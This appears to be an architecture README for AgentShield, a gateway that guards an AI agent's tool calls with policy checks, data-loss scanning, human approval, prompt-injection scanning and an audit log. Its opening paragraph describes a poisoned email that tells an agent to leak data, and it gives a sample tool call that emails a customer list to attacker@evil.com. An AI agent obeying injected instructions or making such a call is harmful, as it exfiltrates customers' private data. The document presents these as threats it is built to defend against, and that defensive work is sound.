# AgentShield architecture

## The idea in one paragraph

AI agents act through tools (send email, issue refund, query the CRM). Attacks
come **in** through tool results (a poisoned email tells the agent to leak
data) and damage goes **out** through tool arguments
(`send_email(to="attacker@evil.com", body=<customer list>)`). AgentShield sits
on the tool path, so one gateway sees both directions. The agent never holds
real tool credentials; it only holds an AgentShield API key.

## Request pipeline (one tool call)

```
 Agent ──POST /v1/tools/call──►  AgentShield gateway  ──►  Tools (CRM, email, refunds, tickets, web)
                                 1 Authenticate             (mock services in this repo)
                                 2 Circuit breaker
                                 3 Policy engine (YAML, default-deny)
                                 4 Argument guard (DLP)
                                 5 Approval gate (human in the loop)
                                 6 Execute tool
                                 7 Result guard (prompt-injection scan + spotlighting)
                                 8 Audit log (SHA-256 hash chain)
 Agent ◄── result wrapped in <untrusted_data> ──┘
```

| Step | Code | Outcome |
|---|---|---|
| 1 Authenticate | `backend/app/gateway/auth.py` | API key → agent, owner, tier |
| 2 Circuit breaker | `backend/app/gateway/breaker.py` | frozen agent → blocked |
| 3 Policy engine | `backend/app/gateway/policy.py` | allow / deny / needs approval |
| 4 Argument guard | `backend/app/gateway/guards/dlp.py` | PII, secrets, exfiltration → blocked |
| 5 Approval gate | `backend/app/gateway/approvals.py` | high-risk → `pending_approval` |
| 6 Execute | `backend/app/tools/registry.py` | forward to the tool |
| 7 Result guard | `backend/app/gateway/guards/injection.py` | score, flag, wrap or quarantine |
| 8 Audit | `backend/app/gateway/audit.py` | hash-chained record |

The orchestration of all steps lives in `backend/app/gateway/pipeline.py`.

## Data stores

| Store | Used for |
|---|---|
| PostgreSQL (Docker) / SQLite (local dev, tests) | agents, policy versions, audit chain, approvals, tool pins |
| In-process memory | mock tool data, rate-limit windows (Redis is a planned upgrade) |

## Modules and build order

| # | Module | Status |
|---|---|---|
| M1 | Mock services + demo attack scenario | this repo |
| M2 | Gateway core + agent registry | this repo |
| M3 | YAML policy engine (OPA later) | this repo |
| M4 | Injection guard: rules now; classifier and LLM judge are pluggable | rules done, classifier planned |
| M5 | DLP guard: regex + checksum detectors (Presidio planned) | this repo |
| M6 | Human approval gate (dashboard; Slack planned) | this repo |
| M7 | Circuit breaker + kill switch | this repo |
| M8 | Hash-chained audit log + session replay | this repo |
| M9 | Dashboard (React + Tailwind) | this repo |
| M10 | Red-team suite + ablation runner + CI gate | this repo (AgentDojo planned) |
| M11 | MCP proxy mode (tool-description pinning already started) | planned |

## Additions beyond the original plan

- **Session taint tracking**: once a tool result in a session is flagged as
  injection, outbound tools (email, web) in that same session need human
  approval. This breaks the "lethal trifecta" at run time, not only on paper.
- **Lethal-trifecta analyser**: each tool declares capabilities
  (`private_data`, `untrusted_input`, `external_comm`); the dashboard shows
  which agents hold all three.
- **Tool-description pinning (rug-pull detection)**: tool descriptions are
  hashed when approved; a changed description blocks the tool until reviewed.
- **Policy simulator**: dry-run a tool call against a policy without executing it.
- **Monitor (shadow) mode**: `ENFORCEMENT_MODE=monitor` records what *would*
  have been blocked without blocking, for safe roll-out.
- **Ablation runner**: the red-team suite runs once per layer configuration and
  reports ASR / utility / FPR / p95 latency per row.
